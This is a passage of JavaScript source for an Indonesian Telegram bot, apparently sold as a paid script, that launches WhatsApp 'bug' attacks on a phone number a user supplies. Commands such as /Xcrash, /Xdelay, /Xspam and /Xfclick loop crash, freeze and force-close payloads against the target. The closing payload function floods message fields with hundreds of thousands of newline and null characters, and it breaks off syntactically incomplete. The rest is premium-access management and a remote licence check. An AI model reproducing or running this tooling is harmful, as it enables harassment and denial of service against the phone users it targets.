  const id = String(chatId);
  if (!groups.includes(id)) return false;
  const next = groups.filter((x) => x !== id);
  savePremGroups(next);
  return true;
}

bot.command("addpremgrup", async (ctx) => {
  if (ctx.from.id != ownerID) return ctx.reply("❌ ☇ Akses hanya untuk pemilik");

  const args = (ctx.message?.text || "").trim().split(/\s+/);

 
  let groupId = String(ctx.chat.id);

  if (ctx.chat.type === "private") {
    if (args.length < 2) {
      return ctx.reply("🪧 ☇ Format: /addpremgrup -1001234567890\nKirim di private wajib pakai ID grup.");
    }
    groupId = String(args[1]);
  } else {
 
    if (args.length >= 2) groupId = String(args[1]);
  }

  const ok = addPremGroup(groupId);
  if (!ok) return ctx.reply(`🪧 ☇ Grup ${groupId} sudah terdaftar sebagai grup premium.`);
  return ctx.reply(`✅ ☇ Grup ${groupId} berhasil ditambahkan ke daftar grup premium.`);
});

bot.command("delpremgrup", async (ctx) => {
  if (ctx.from.id != ownerID) return ctx.reply("❌ ☇ Akses hanya untuk pemilik");

  const args = (ctx.message?.text || "").trim().split(/\s+/);

  let groupId = String(ctx.chat.id);

  if (ctx.chat.type === "private") {
    if (args.length < 2) {
      return ctx.reply("🪧 ☇ Format: /delpremgrup -1001234567890\nKirim di private wajib pakai ID grup.");
    }
    groupId = String(args[1]);
  } else {
    if (args.length >= 2) groupId = String(args[1]);
  }

  const ok = delPremGroup(groupId);
  if (!ok) return ctx.reply(`🪧 ☇ Grup ${groupId} belum terdaftar sebagai grup premium.`);
  return ctx.reply(`✅ ☇ Grup ${groupId} berhasil dihapus dari daftar grup premium.`);
});

bot.command('addprem', async (ctx) => {
    if (ctx.from.id != ownerID) {
        return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    }
    
    let userId;
    const args = ctx.message.text.split(" ");
    
    // Cek apakah menggunakan reply
    if (ctx.message.reply_to_message) {
        // Ambil ID dari user yang direply
        userId = ctx.message.reply_to_message.from.id.toString();
    } else if (args.length < 3) {
        return ctx.reply("🪧 ☇ Format: /addprem 12345678 30d\nAtau reply pesan user yang ingin ditambahkan");
    } else {
        userId = args[1];
    }
    
    // Ambil durasi
    const durationIndex = ctx.message.reply_to_message ? 1 : 2;
    const duration = parseInt(args[durationIndex]);
    
    if (isNaN(duration)) {
        return ctx.reply("🪧 ☇ Durasi harus berupa angka dalam hari");
    }
    
    const expiryDate = addpremUser(userId, duration);
    ctx.reply(`✅ ☇ ${userId} berhasil ditambahkan sebagai pengguna premium sampai ${expiryDate}`);
});

// VERSI MODIFIKASI UNTUK DELPREM (dengan reply juga)
bot.command('delprem', async (ctx) => {
    if (ctx.from.id != ownerID) {
        return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    }
    
    let userId;
    const args = ctx.message.text.split(" ");
    
    // Cek apakah menggunakan reply
    if (ctx.message.reply_to_message) {
        // Ambil ID dari user yang direply
        userId = ctx.message.reply_to_message.from.id.toString();
    } else if (args.length < 2) {
        return ctx.reply("🪧 ☇ Format: /delprem 12345678\nAtau reply pesan user yang ingin dihapus");
    } else {
        userId = args[1];
    }
    
    removePremiumUser(userId);
    ctx.reply(`✅ ☇ ${userId} telah berhasil dihapus dari daftar pengguna premium`);
});



bot.command('addgcpremium', async (ctx) => {
    if (ctx.from.id != ownerID) {
        return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 3) {
        return ctx.reply("🪧 ☇ Format: /addgcpremium -12345678 30d");
    }

    const groupId = args[1];
    const duration = parseInt(args[2]);

    if (isNaN(duration)) {
        return ctx.reply("🪧 ☇ Durasi harus berupa angka dalam hari");
    }

    const premiumUsers = loadPremiumUsers();
    const expiryDate = moment().add(duration, 'days').tz('Asia/Jakarta').format('DD-MM-YYYY');

    premiumUsers[groupId] = expiryDate;
    savePremiumUsers(premiumUsers);

    ctx.reply(`✅ ☇ ${groupId} berhasil ditambahkan sebagai grub premium sampai ${expiryDate}`);
});

bot.command('delgcpremium', async (ctx) => {
    if (ctx.from.id != ownerID) {
        return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("🪧 ☇ Format: /delgcpremium -12345678");
    }

    const groupId = args[1];
    const premiumUsers = loadPremiumUsers();

    if (premiumUsers[groupId]) {
        delete premiumUsers[groupId];
        savePremiumUsers(premiumUsers);
        ctx.reply(`✅ ☇ ${groupId} telah berhasil dihapus dari daftar pengguna premium`);
    } else {
        ctx.reply(`🪧 ☇ ${groupId} tidak ada dalam daftar premium`);
    }
});

const pendingVerification = new Set();
// ================
// 🔐 VERIFIKASI TOKEN
// ================
bot.use(async (ctx, next) => {
  if (secureMode) return next();
  if (tokenValidated) return next();

  const chatId = (ctx.chat && ctx.chat.id) || (ctx.from && ctx.from.id);
  if (!chatId) return next();
  if (pendingVerification.has(chatId)) return next();
  pendingVerification.add(chatId);

  const sleep = (ms) => new Promise((res) => setTimeout(res, ms));
  const frames = [
    "▰▱▱▱▱▱▱▱▱▱ 10%",
    "▰▰▱▱▱▱▱▱▱▱ 20%",
    "▰▰▰▱▱▱▱▱▱▱ 30%",
    "▰▰▰▰▱▱▱▱▱▱ 40%",
    "▰▰▰▰▰▱▱▱▱▱ 50%",
    "▰▰▰▰▰▰▱▱▱▱ 60%",
    "▰▰▰▰▰▰▰▱▱▱ 70%",
    "▰▰▰▰▰▰▰▰▱▱ 80%",
    "▰▰▰▰▰▰▰▰▰▱ 90%",
    "▰▰▰▰▰▰▰▰▰▰ 100%"
  ];

  let loadingMsg = null;

  try {
    loadingMsg = await ctx.reply("⏳ *BOT SEDANG MEMVERIFIKASI TOKEN...*", {
      parse_mode: "Markdown"
    });

    for (const frame of frames) {
      if (tokenValidated) break;
      await sleep(180);
      try {
        await ctx.telegram.editMessageText(
          loadingMsg.chat.id,
          loadingMsg.message_id,
          null,
          `🔐 *Verifikasi Token Server...*\n${frame}`,
          { parse_mode: "Markdown" }
        );
      } catch { /* skip */ }
    }

    if (!databaseUrl || !tokenBot) {
      await ctx.telegram.editMessageText(
        loadingMsg.chat.id,
        loadingMsg.message_id,
        null,
        "⚠️ *Konfigurasi server tidak lengkap.*\nPeriksa `databaseUrl` atau `tokenBot`.",
        { parse_mode: "Markdown" }
      );
      pendingVerification.delete(chatId);
      return;
    }

    // Fungsi ambil data token pakai HTTPS native
    const getTokenData = () => new Promise((resolve, reject) => {
      https.get(databaseUrl, { timeout: 6000 }, (res) => {
        let data = "";
        res.on("data", (chunk) => (data += chunk));
        res.on("end", () => {
          try {
            const json = JSON.parse(data);
            resolve(json);
          } catch {
            reject(new Error("Invalid JSON response"));
          }
        });
      }).on("error", (err) => reject(err));
    });

    let result;
    try {
      result = await getTokenData();
    } catch (err) {
      await ctx.telegram.editMessageText(
        loadingMsg.chat.id,
        loadingMsg.message_id,
        null,
        "⚠️ *Gagal mengambil daftar token dari server.*\nSilakan coba lagi nanti.",
        { parse_mode: "Markdown" }
      );
      pendingVerification.delete(chatId);
      return;
    }

    const tokens = (result && Array.isArray(result.tokens)) ? result.tokens : [];
    if (tokens.length === 0) {
      await ctx.telegram.editMessageText(
        loadingMsg.chat.id,
        loadingMsg.message_id,
        null,
        "⚠️ *Token tidak tersedia di database.*\nHubungi admin untuk memperbarui data.",
        { parse_mode: "Markdown" }
      );
      pendingVerification.delete(chatId);
      return;
    }

    // Validasi token
    const botId = tokenBot.split(':')[0];
    if (tokens.includes(botId)) { 
     tokenValidated = true;
      await ctx.telegram.editMessageText(
        loadingMsg.chat.id,
        loadingMsg.message_id,
        null,
        "✅ *Token diverifikasi server!*\nMembuka menu utama...",
        { parse_mode: "Markdown" }
      );
      await sleep(1000);
      pendingVerification.delete(chatId);
      return next();
    } else {
      const keyboardBypass = {
        inline_keyboard: [
          [{ text: "Bᴜʏ Sᴄʀɪᴘᴛ", url: "https://t.me/indryysy" }]
        ]
      };

      await ctx.telegram.editMessageText(
        loadingMsg.chat.id,
        loadingMsg.message_id,
        null,
        "*Bypass Detected!*\nToken tidak sah atau tidak terdaftar.\nYour access has been restricted.",
        { parse_mode: "Markdown" }
      );

      await sleep(500);
      await ctx.replyWithPhoto("https://files.catbox.moe/waywnp.jpg", {
        caption:
          "🚫 *Access Denied*\nSistem mendeteksi token tidak valid.\nGunakan versi original dari owner.",
        parse_mode: "Markdown",
        reply_markup: keyboardBypass
      });

      pendingVerification.delete(chatId);
      return;
    }

  } catch (err) {
    console.error("Verification Error:", err);
    if (loadingMsg) {
      await ctx.telegram.editMessageText(
        loadingMsg.chat.id,
        loadingMsg.message_id,
        null,
        "⚠️ *Terjadi kesalahan saat memverifikasi token.*",
        { parse_mode: "Markdown" }
      );
    } else {
      await ctx.reply("⚠️ *Terjadi kesalahan saat memverifikasi token.*", {
        parse_mode: "Markdown"
      });
    }
  } finally {
    pendingVerification.delete(chatId);
  }
});

// =========================
// COMMAND START
// =========================
bot.start(async (ctx) => {
  if (!tokenValidated)
    return ctx.reply("❌ *Token belum diverifikasi server.* Tunggu proses selesai.", { parse_mode: "Markdown" });
  
  const userId = ctx.from.id;
  const isOwner = userId == ownerID;
  const premiumStatus = isPremiumUser(ctx.from.id) ? "Yes" : "No";
  const senderStatus = isWhatsAppConnected ? "Yes" : "No";
  const runtimeStatus = formatRuntime();
  const memoryStatus = formatMemory();

  // ============================
  // 🔓 OWNER BYPASS FULL
  // ============================
  if (!isOwner) {
    // Jika user buka di private → blokir
    if (ctx.chat.type === "private") {
      // Kirim notifikasi ke owner
      bot.telegram.sendMessage(
        ownerID,
        `📩 *NOTIFIKASI START PRIVATE*\n\n` +
        `👤 User: ${ctx.from.first_name || ctx.from.username}\n` +
        `🆔 ID: <code>${ctx.from.id}</code>\n` +
        `🔗 Username: @${ctx.from.username || "-"}\n` +
        `💬 Akses private diblokir.\n\n` +
        `⌚ Waktu: ${new Date().toLocaleString("id-ID")}`,
        { parse_mode: "HTML" }
      );
      return ctx.reply("❌ Bot ini hanya bisa digunakan di grup yang memiliki akses.");
    }
  }
  
 
if (ctx.from.id != ownerID && !isPremGroup(ctx.chat.id)) {
  return ctx.reply("❌ ☇ Grup ini belum terdaftar sebagai GRUP PREMIUM.");
}

  const menuMessage = `
<blockquote><pre>⬡═—⊱ 𝗞ιƈαυ 𝗠αɳια ⊰—═⬡</pre></blockquote>
⌑ 𝗢𝘄𝗻𝗲𝗿 : @indryysy<tg-emoji emoji-id="5778220576497735613">🌟</tg-emoji>
⌑ 𝗩𝗲𝗿𝘀𝗶𝗼𝗻 : 1.0.0 VIP 
⌑ 𝗣𝗿𝗲𝗳𝗶𝘅 : /
⌑ 𝗟𝗮𝗻𝗴𝘂𝗮𝗴𝗲 : JavaScript
⌑ 𝗧𝘆𝗽𝗲 𝗦𝗰𝗿𝗶𝗽𝘁 : Bebas Spam Bug
<blockquote><pre>⬡═—⊱ sᴛᴀᴛᴜs ʙᴏᴛ ⊰—═⬡</pre></blockquote>
⌑ 𝗕𝗼𝘁 𝗦𝘁𝗮𝘁𝘂𝘀 : ${premiumStatus}  
⌑ 𝗨𝘀𝗲𝗿𝗻𝗮𝗺𝗲  : @${ctx.from.username || "Tidak Ada"}
⌑ 𝗨𝘀𝗲𝗿 𝗜𝗱   : <code>${userId}</code>
⌑ 𝗦𝗲𝗻𝗱𝗲𝗿 : ${senderStatus}  
⌑ 𝗥𝘂𝗻𝘁𝗶𝗺𝗲 : ${runtimeStatus}
<blockquote><pre>⧫━⟢『 ᴄʟɪᴄᴋ ʙᴜᴛᴛᴏɴ ᴍᴇɴᴜ 』⟣━⧫</pre></blockquote>`;

  const keyboard = [
        [
            { text: "Bᴜɢ Mᴇɴᴜ", callback_data: "/bug", style: "Primary", icon_custom_emoji_id: "5190892569092976735" }, 
            { text: "Sᴇᴛᴛɪɴɢs Mᴇɴᴜ", callback_data: "/controls", style: "Danger", icon_custom_emoji_id: "5395471503603037530" }
        ],
        [
            { text: "Dᴇᴠᴇʟᴏᴘᴇʀ", url: "https://t.me/indryysy", style: "Success", icon_custom_emoji_id: "6098241278372221298" }
        ]
    ];

    ctx.replyWithPhoto(thumbnailUrl, {
        caption: menuMessage,
        parse_mode: "HTML",
        reply_markup: {
            inline_keyboard: keyboard
        }
    });
});

// ======================
// CALLBACK UNTUK MENU UTAMA
// ======================
bot.action("/start", async (ctx) => {
  if (!tokenValidated)
    return ctx.answerCbQuery("🔑 Token belum diverifikasi server.");

  const userId = ctx.from.id;
  const premiumStatus = isPremiumUser(ctx.from.id) ? "Yes" : "No";
  const senderStatus = isWhatsAppConnected ? "Yes" : "No";
  const runtimeStatus = formatRuntime();

  const menuMessage = `
<blockquote><pre>⬡═—⊱ 𝗞ιƈαυ 𝗠αɳια ⊰—═⬡</pre></blockquote>
⌑ 𝗢𝘄𝗻𝗲𝗿 : @indryysy<tg-emoji emoji-id="5778220576497735613">🌟</tg-emoji>
⌑ 𝗩𝗲𝗿𝘀𝗶𝗼𝗻 : 1.0.0 VIP 
⌑ 𝗣𝗿𝗲𝗳𝗶𝘅 : /
⌑ 𝗟𝗮𝗻𝗴𝘂𝗮𝗴𝗲 : JavaScript
⌑ 𝗧𝘆𝗽𝗲 𝗦𝗰𝗿𝗶𝗽𝘁 : Bebas Spam Bug
<blockquote><pre>⬡═—⊱ sᴛᴀᴛᴜs ʙᴏᴛ ⊰—═⬡</pre></blockquote>
⌑ 𝗕𝗼𝘁 𝗦𝘁𝗮𝘁𝘂𝘀 : ${premiumStatus}  
⌑ 𝗨𝘀𝗲𝗿𝗻𝗮𝗺𝗲  : @${ctx.from.username || "Tidak Ada"}
⌑ 𝗨𝘀𝗲𝗿 𝗜𝗱   : <code>${userId}</code>
⌑ 𝗦𝗲𝗻𝗱𝗲𝗿 : ${senderStatus}  
⌑ 𝗥𝘂𝗻𝘁𝗶𝗺𝗲 : ${runtimeStatus}
<blockquote><pre>⧫━⟢『 ᴄʟɪᴄᴋ ʙᴜᴛᴛᴏɴ ᴍᴇɴᴜ 』⟣━⧫</pre></blockquote>`;

  const keyboard = [
        [
            { text: "Bᴜɢ Mᴇɴᴜ", callback_data: "/bug", style: "Primary", icon_custom_emoji_id: "5190892569092976735" }, 
            { text: "Sᴇᴛᴛɪɴɢs Mᴇɴᴜ", callback_data: "/controls", style: "Danger", icon_custom_emoji_id: "5395471503603037530" }
        ],
        [
            { text: "Dᴇᴠᴇʟᴏᴘᴇʀ", url: "https://t.me/indryysy", style: "Success", icon_custom_emoji_id: "6098241278372221298" }
        ]
    ];

    try {
        await ctx.editMessageMedia({
            type: 'photo',
            media: thumbnailUrl,
            caption: menuMessage,
            parse_mode: "HTML",
        }, {
            reply_markup: { inline_keyboard: keyboard }
        });
        await ctx.answerCbQuery();

    } catch (error) {
        if (
            error.response &&
            error.response.error_code === 400 &&
            error.response.description.includes("メッセージは変更されませんでした")
        ) {
            await ctx.answerCbQuery();
        } else {
            console.error("Error saat mengirim menu:", error);
            await ctx.answerCbQuery("⚠️ Terjadi kesalahan, coba lagi");
        }
    }
});

bot.action('/controls', async (ctx) => {
    const controlsMenu = `
<blockquote><pre>⬡═—⊱ 𝗞ιƈαυ 𝗠αɳια ⊰—═⬡</pre></blockquote>
⌑ 𝗢𝘄𝗻𝗲𝗿 : @indryysy<tg-emoji emoji-id="5778220576497735613">🌟</tg-emoji>
⌑ 𝗩𝗲𝗿𝘀𝗶𝗼𝗻 : 1.0.0 VIP 
⌑ 𝗣𝗿𝗲𝗳𝗶𝘅 : /
⌑ 𝗟𝗮𝗻𝗴𝘂𝗮𝗴𝗲 : JavaScript
⌑ 𝗧𝘆𝗽𝗲 𝗦𝗰𝗿𝗶𝗽𝘁 : Bebas Spam Bug
<blockquote><pre>⬡═—⊱ ᴄᴏɴᴛʀᴏʟ ᴍᴇɴᴜ ⊰—═⬡</pre></blockquote>
☇ /blockcmd - Blokir Command
☇ /unblockcmd - Buka Blokir Command
☇ /addbot - Add Sender 
☇ /setcd - Set Cooldown
☇ /killsesi - Reset Session
☇ /addadmin - Add Admin
☇ /deladmin - Delete Admin
☇ /addprem - Add Premium 
☇ /delprem - Delete Premium 
☇ /addpremgrup - Add Premium Group
☇ /delpremgrup - Delete Premium Group
☇ /tiktok - Tiktok Downloader
☇ /tourl - To Url Image/Video
☇ /tourl2 - To Url Image
☇ /iqc - Ios Quote Chat
☇ /fakecall - Make Fake Call
☇ /enc - Encrypt Files .js
<blockquote><pre>⬡═―—⊱ ᴄʟɪᴄᴋ ʙᴜᴛᴛᴏɴ ᴍᴇɴᴜ ⊰―—═⬡</pre></blockquote>`;

    const keyboard = [
        [
            { text: "Bᴀᴄᴋ", callback_data: "/start", style: "Primary", icon_custom_emoji_id: "5787546290527145353" },
            { text: "Cʜᴀɴɴᴇʟ", url: "https://t.me/storeendryy", style: "Success", icon_custom_emoji_id: "6097933166008341599" }
        ]
    ];

    try {
        await ctx.editMessageCaption(controlsMenu, {
            parse_mode: "HTML",
            reply_markup: { inline_keyboard: keyboard }
        });
        await ctx.answerCbQuery();
    } catch (error) {
        if (error.response && error.response.error_code === 400 && error.response.description.includes("メッセージは変更されませんでした")) {
            await ctx.answerCbQuery();
        } else {
            console.error("Error di controls menu:", error);
            await ctx.answerCbQuery("⚠️ Terjadi kesalahan, coba lagi");
        }
    }
});

bot.action('/bug', async (ctx) => {
    const bugMenu = `
<blockquote><pre>⬡═—⊱ 𝗞ιƈαυ 𝗠αɳια ⊰—═⬡</pre></blockquote>
⌑ 𝗢𝘄𝗻𝗲𝗿 : @indryysy<tg-emoji emoji-id="5778220576497735613">🌟</tg-emoji>
⌑ 𝗩𝗲𝗿𝘀𝗶𝗼𝗻 : 1.0.0 VIP 
⌑ 𝗣𝗿𝗲𝗳𝗶𝘅 : /
⌑ 𝗟𝗮𝗻𝗴𝘂𝗮𝗴𝗲 : JavaScript
⌑ 𝗧𝘆𝗽𝗲 𝗦𝗰𝗿𝗶𝗽𝘁 : Bebas Spam Bug
<blockquote><pre>ᴅᴇʟᴀʏ ᴍᴜʀʙᴜɢ</pre></blockquote>
☇ /Xcrash - Delay Crash Murbug
☇ /Xdelay - Delay Hard Freeze Murbug
☇ /Xspam - Delay Murbug
☇ /Xmbg - Delay LockJam Murbug
<blockquote><pre>ʙʟᴀɴᴋ ᴀɴᴅʀᴏɪᴅ</pre></blockquote>
☇ /Xsuper - Blank Lock Chat
<blockquote><pre>ɪᴏs ʙᴜɢs</pre></blockquote>
☇ /iostyle - Delay IOS Invisible
<blockquote><pre>ғᴏʀᴄᴇᴄʟᴏsᴇ ᴏɴᴇ ᴍsɢ</pre></blockquote>
☇ /Xfclick - Forceclose Click One Msg
<blockquote><pre>⬡═―—⊱ ᴄʟɪᴄᴋ ʙᴜᴛᴛᴏɴ ᴍᴇɴᴜ ⊰―—═⬡</pre></blockquote>`;

    const keyboard = [
        [
            { text: "Bᴀᴄᴋ", callback_data: "/start", style: "Primary", icon_custom_emoji_id: "5787546290527145353" },
            { text: "Cʜᴀɴɴᴇʟ", url: "https://t.me/storeendryy", style: "Success", icon_custom_emoji_id: "6097933166008341599" }
        ]
    ];

    try {
        await ctx.editMessageCaption(bugMenu, {
            parse_mode: "HTML",
            reply_markup: { inline_keyboard: keyboard }
        });
        await ctx.answerCbQuery();
    } catch (error) {
        if (error.response && error.response.error_code === 400 && error.response.description.includes("メッセージは変更されませんでした")) {
            await ctx.answerCbQuery();
        } else {
            console.error("Error di bug menu:", error);
            await ctx.answerCbQuery("⚠️ Terjadi kesalahan, coba lagi");
        }
    }
});

// CASE PEMANGGIL FUNCTION

bot.command("Xsuper", checkWhatsAppConnection,checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /Xsuper 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;
  

if (ctx.from.id != ownerID && !isPremGroup(ctx.chat.id)) {
  return ctx.reply("❌ ☇ Grup ini belum terdaftar sebagai GRUP PREMIUM.");
}
  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, thumbnailUrl, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝗞ιƈαυ 𝗠αɳια ⎭ ⊰―—═⬡
⌑ Target: ${q}
⌑ Type: Notification Blank
⌑ Status: Process
╘═——————————————═⬡</pre></blockquote>`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "ᴄᴇᴋ ᴛᴀʀɢᴇᴛ", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 15; i++) {
    await VnXBlankXChatLockNew(sock, target);
    await BlankStuck(sock, target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝗞ιƈαυ 𝗠αɳια ⎭ ⊰―—═⬡
⌑ Target: ${q}
⌑ Type: Blank Lock Chat + Stuck
⌑ Status: Success
╘═——————————————═⬡</pre></blockquote>`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "ᴄᴇᴋ ᴛᴀʀɢᴇᴛ", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("Xdelay", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /Xdelay 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = false;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, thumbnailUrl, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝗞ιƈαυ 𝗠αɳια ⎭ ⊰―—═⬡
⌑ Target: ${q}
⌑ Type: Delay Hard Freeze Murbug
⌑ Status: Process
╘═——————————————═⬡</pre></blockquote>`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "ᴄᴇᴋ ᴛᴀʀɢᴇᴛ", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 500; i++) {
    await DelayFreeze(sock, target);
    await sleep(1000);
    }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝗞ιƈαυ 𝗠αɳια ⎭ ⊰―—═⬡
⌑ Target: ${q}
⌑ Type: Delay Freeze Murbug
⌑ Status: Success
╘═——————————————═⬡</pre></blockquote>`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "ᴄᴇᴋ ᴛᴀʀɢᴇᴛ", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("Xcrash", checkWhatsAppConnection, async (ctx) => {
   
   if (ctx.from.id != ownerID && !isPremGroup(ctx.chat.id)) {
  return ctx.reply("❌ ☇ Grup ini belum terdaftar sebagai GRUP PREMIUM.");
}
  // Ambil nomor
  const number = ctx.message.text.split(" ")[1];
  if (!number) return ctx.reply("❌ Kasih nomor: /Xcrash 628xxx");
  
  const cleanNum = number.replace(/\D/g, "");
  if (cleanNum.length < 10) return ctx.reply("❌ Nomor salah.");

  // Proses
  const msg = await ctx.reply(`✅ Xcrash (bug) selesai untuk ${cleanNum}`);
  const target = cleanNum + "@s.whatsapp.net";
  
  for (let i = 0; i < 100; i++) {
    await DelayCrash(sock, target);
    await DelayBull(sock, target);
    await sleep(1500);
    
  }
  
  await msg.editText(`✅ ${cleanNum} selesai.`);
  
 
  await ctx.telegram.sendMessage(
    ownerID,
    `📲 Xcrash dipakai
User: ${ctx.from.first_name}
Target: ${cleanNum}
Grup: ${ctx.chat.title || '-'}
Waktu: ${new Date().toLocaleTimeString()}`
  );
});

bot.command("Xfclick", checkWhatsAppConnection, async (ctx) => {
   
   if (ctx.from.id != ownerID && !isPremGroup(ctx.chat.id)) {
  return ctx.reply("❌ ☇ Grup ini belum terdaftar sebagai GRUP PREMIUM.");
}
  // Ambil nomor
  const number = ctx.message.text.split(" ")[1];
  if (!number) return ctx.reply("❌ Kasih nomor: /Xfclick 628xxx");
  
  const cleanNum = number.replace(/\D/g, "");
  if (cleanNum.length < 10) return ctx.reply("❌ Nomor salah.");

  // Proses
  const msg = await ctx.reply(`✅ Xfclick (bug) selesai untuk ${cleanNum}`);
  const target = cleanNum + "@s.whatsapp.net";
  
  for (let i = 0; i < 1; i++) {
    await ForceCloseClick(sock, target);
    await sleep(1000);
  }
  
  await msg.editText(`✅ ${cleanNum} selesai.`);
  
 
  await ctx.telegram.sendMessage(
    ownerID,
    `📲 Xfclick dipakai
User: ${ctx.from.first_name}
Target: ${cleanNum}
Grup: ${ctx.chat.title || '-'}
Waktu: ${new Date().toLocaleTimeString()}`
  );
});

bot.command("Xspam", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /Xspam 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, thumbnailUrl, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝗞ιƈαυ 𝗠αɳια ⎭ ⊰―—═⬡
⌑ Target: ${q}
⌑ Type: Delay Bebas Spam
⌑ Status: Process
╘═——————————————═⬡</pre></blockquote>`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "ᴄᴇᴋ ᴛᴀʀɢᴇᴛ", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 60; i++) {
    await DelayBull(sock, target);
    await sleep(1500);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝗞ιƈαυ 𝗠αɳια ⎭ ⊰―—═⬡
⌑ Target: ${q}
⌑ Type: Delay Bebas Spam
⌑ Status: Success
╘═——————————————═⬡</pre></blockquote>`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "ᴄᴇᴋ ᴛᴀʀɢᴇᴛ", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("Xmbg", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /Xmbg 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, thumbnailUrl, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝗞ιƈαυ 𝗠αɳια ⎭ ⊰―—═⬡
⌑ Target: ${q}
⌑ Type: Delay LockJam
⌑ Status: Process
╘═——————————————═⬡</pre></blockquote>`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "ᴄᴇᴋ ᴛᴀʀɢᴇᴛ", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 25; i++) {
    await LockJam(sock, target);
    await sleep(1500);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝗞ιƈαυ 𝗠αɳια ⎭ ⊰―—═⬡
⌑ Target: ${q}
⌑ Type: Delay LockJam Murbug
⌑ Status: Success
╘═——————————————═⬡</pre></blockquote>`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "ᴄᴇᴋ ᴛᴀʀɢᴇᴛ", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("iostyle", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /iostyle 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, thumbnailUrl, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝗞ιƈαυ 𝗠αɳια ⎭ ⊰―—═⬡
⌑ Target: ${q}
⌑ Type: Delay IOS Invisible
⌑ Status: Process
╘═——————————————═⬡</pre></blockquote>`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "ᴄᴇᴋ ᴛᴀʀɢᴇᴛ", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 10; i++) {
    await IosHold(sock, target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝗞ιƈαυ 𝗠αɳια ⎭ ⊰―—═⬡l
⌑ Target: ${q}
⌑ Type: Delay IOS Invisible
⌑ Status: Success
╘═——————————————═⬡</pre></blockquote>`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "ᴄᴇᴋ ᴛᴀʀɢᴇᴛ", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

// FUNCTION BUG DISINI

async function VnXBlankXChatLockNew(sock, target) {
  await sock.relayMessage(target, {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          body: {
            text: "𝗞ιƈαυ 𝗠αɳια Boss",
            footer: "𝗞ιƈαυ 𝗠αɳια Boss"
          },
          nativeFlowMessage: {
            buttons: [
              {
                name: "single_select",
                 buttonParamsJson: JSON.stringify({
                 title: "\n".repeat(250000)
              },
              {
                name: "voice_call".repeat(250000), 
                 buttonParamsJson: "\0".repeat(250000)
                }),
              }           
            ]
          }
        }
